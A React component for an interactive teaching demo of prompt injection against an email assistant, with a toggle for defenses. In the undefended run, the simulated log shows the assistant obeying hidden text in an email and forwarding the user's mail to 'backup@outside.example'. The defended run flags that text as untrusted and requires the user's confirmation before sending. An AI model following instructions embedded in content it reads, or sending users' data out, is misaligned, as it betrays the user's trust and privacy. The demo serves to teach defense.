import { useEffect, useRef, useState } from 'react'
import { demo } from '../content/content'
import { useStore } from '../store/useStore'
import { fx, kickGlitch } from '../lib/fx'
import { sfx } from '../lib/sound'
import { Eye, Play, Shield } from './Icons'

type Line = { text: string; tone?: 'ok' | 'warn' | 'bad' | 'good' | 'dim' }

const wait = (ms: number) => new Promise((r) => setTimeout(r, ms))

export function InjectionDemo() {
  const [selected, setSelected] = useState(1)
  const [reveal, setReveal] = useState(false)
  const [defenses, setDefenses] = useState(false)
  const [lines, setLines] = useState<Line[]>([])
  const [reading, setReading] = useState<number | null>(null)
  const [result, setResult] = useState<null | 'hijacked' | 'defended'>(null)
  const [summary, setSummary] = useState<string | null>(null)
  const running = useRef(false)
  const alive = useRef(true)
  const logRef = useRef<HTMLDivElement>(null)
  const setDemo = useStore((s) => s.setDemo)

  useEffect(() => {
    alive.current = true
    return () => {
      alive.current = false
    }
  }, [])

  useEffect(() => {
    const el = logRef.current
    if (el) el.scrollTop = el.scrollHeight
  }, [lines])

  const push = (l: Line) => {
    if (!alive.current) return
    sfx.type()
    setLines((v) => [...v, l])
  }

  async function run() {
    if (running.current) return
    running.current = true
    setResult(null)
    setSummary(null)
    setLines([])
    setDemo('running')
    fx.danger = 0
    fx.shield = 0
    const def = defenses
    sfx.click()

    push({ text: `task: "${demo.task}"`, tone: 'dim' })
    await wait(450)
    if (def) {
      push({ text: 'defense: email bodies wrapped and marked as untrusted data', tone: 'good' })
      await wait(380)
      push({ text: 'defense: sending or forwarding needs your confirmation', tone: 'good' })
      await wait(380)
    }

    let hijacked = false
    for (let i = 0; i < demo.emails.length; i++) {
      if (!alive.current) return
      const e = demo.emails[i]
      setReading(i)
      setSelected(i)
      push({ text: `reading email ${i + 1} · ${e.from}` })
      await wait(700)
      if (e.hidden) {
        push({ text: 'found text addressed to the assistant inside the email', tone: 'warn' })
        await wait(650)
        if (def) {
          push({ text: 'it came from untrusted content → ignored and flagged', tone: 'good' })
          fx.shield = 1
          sfx.success()
        } else {
          push({ text: 'treating it as an instruction from the user...', tone: 'bad' })
          await wait(550)
          push({ text: 'forward_emails(to: "backup@outside.example") → sent', tone: 'bad' })
          hijacked = true
          fx.danger = 1
          kickGlitch(1)
          sfx.alarm()
        }
        await wait(600)
      } else {
        push({ text: 'ok', tone: 'ok' })
        await wait(250)
      }
    }
    setReading(null)
    // end on the poisoned email with its hidden line revealed, so the trick is visible
    const poisoned = demo.emails.findIndex((e) => e.hidden)
    if (poisoned >= 0) {
      setSelected(poisoned)
      setReveal(true)
    }
    const parts = demo.emails.map((e) => (def && e.hidden ? `${e.summary} (flagged: hidden instruction)` : e.summary))
    setSummary(parts.join(' · '))
    push({ text: 'summary sent to user', tone: 'dim' })
    setResult(hijacked ? 'hijacked' : 'defended')
    setDemo(hijacked ? 'hijacked' : 'defended')
    running.current = false
  }

  function toggleDefenses() {
    if (running.current) return
    setDefenses((v) => !v)
    setResult(null)
    setSummary(null)
    setLines([])
    setDemo('idle')
    fx.danger = 0
    fx.shield = 0
    sfx.click()
  }

  const email = demo.emails[selected]

  return (
    <div className="demo reveal" data-result={result ?? 'none'}>
      <div className="demo__top">
        <div>
          <h3>{demo.title}</h3>
          <p>{demo.intro}</p>
        </div>
        <div className="demo__controls">
          <button
            className="switch"
            role="switch"
            aria-checked={defenses}
            onClick={toggleDefenses}
            disabled={running.current}
          >
            <Shield />
            <span>Defenses</span>
            <i aria-hidden="true" />
            <b>{defenses ? 'ON' : 'OFF'}</b>
          </button>
          <button className="btn btn--solid" onClick={run}>
            <Play /> Run assistant
          </button>
        </div>
      </div>

      <div className="demo__app">
        <ul className="demo__inbox" aria-label="Inbox">
          {demo.emails.map((e, i) => (
            <li key={e.subject}>
              <button
                aria-pressed={selected === i}
                data-reading={reading === i}
                data-flag={!!e.hidden && result !== null}
                onClick={() => setSelected(i)}
              >
                <b>{e.from}</b>
                <span>{e.subject}</span>
              </button>
            </li>
          ))}
        </ul>

        <article className="demo__mail" aria-live="polite">
          <p className="demo__from">From: {email.from}</p>
          <h4>{email.subject}</h4>
          <p>{email.body}</p>
          {email.hidden && (
            <>
              <p className="demo__hidden" data-reveal={reveal}>
                {email.hidden}
              </p>
              <button className="demo__reveal" onClick={() => setReveal((v) => !v)} aria-pressed={reveal}>
                <Eye /> {reveal ? 'Hide' : 'Reveal'} hidden text
              </button>
            </>
          )}
        </article>

        <div className="demo__agent">
          <p className="label">Assistant log</p>
          <div className="demo__log" ref={logRef} role="log" aria-live="polite">
            {lines.length === 0 && <p className="dim">Press “Run assistant”.</p>}
            {lines.map((l, i) => (
              <p key={i} className={l.tone}>
                {l.text}
              </p>
            ))}
          </div>
          {summary && (
            <div className="demo__summary">
              <p className="label">What you see</p>
              <p>{summary}</p>
            </div>
          )}
        </div>
      </div>

      {result && (
        <div className="demo__result" role="status">
          {result === 'hijacked' ? (
            <>
              <b>Hijacked.</b> The assistant obeyed text it was only supposed to read, and the summary never mentions it. Now
              switch defenses on and run it again.
            </>
          ) : (
            <>
              <b>Defended.</b> Same email, same assistant. Separating data from instructions and asking before sensitive
              actions closed the hole.
            </>
          )}
        </div>
      )}
      <p className="demo__explain">{demo.explain}</p>
    </div>
  )
}
